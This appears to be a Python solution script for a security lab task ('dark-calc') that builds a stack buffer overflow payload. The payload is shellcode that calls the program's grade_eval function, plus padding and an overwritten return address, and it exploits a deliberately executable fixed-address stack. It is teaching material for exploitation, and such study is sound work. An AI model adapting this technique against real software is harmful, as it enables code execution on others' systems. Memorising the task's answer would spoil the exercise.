#!/usr/bin/env python3
"""Task 2: inject shellcode on the stack and jump to it (attack/dark-calc).

`dark-calc` runs `init_fixed_stack` (a constructor in .init_array) before
`main`.  It mmap()s a fixed, RWX region at 0x721000000000 with top
0x721000801000 (0x721000000000 + 0x801000), and `__wrap_main` switches `rsp`
to that top.  Both ASLR and NX are therefore disabled: the stack is executable
and the address of the `expression` buffer is fixed at 0x721000800fd0.

Shellcode (13 bytes):

    push rax              ; keep rsp 16-byte aligned for printf inside grade_eval
    mov  edi, 4           ; grade = 4  ->  prints 'A'
    mov  eax, 0x401a87    ; grade_eval
    jmp  rax

We overwrite the saved return address with 0x721000800fd0 so that `ret` at the
end of `input` transfers control to the shellcode.
"""
import struct
import sys

shellcode = (
    b"\x50"                  # push rax  (stack alignment)
    b"\xbf\x04\x00\x00\x00"  # mov edi, 4
    b"\xb8\x87\x1a\x40\x00"  # mov eax, 0x401a87  (grade_eval)
    b"\xff\xe0"              # jmp rax
)

payload = shellcode + b"\x90" * 3 + b"B" * 8 + struct.pack("<Q", 0x721000800FD0)

sys.stdout.buffer.write(payload)
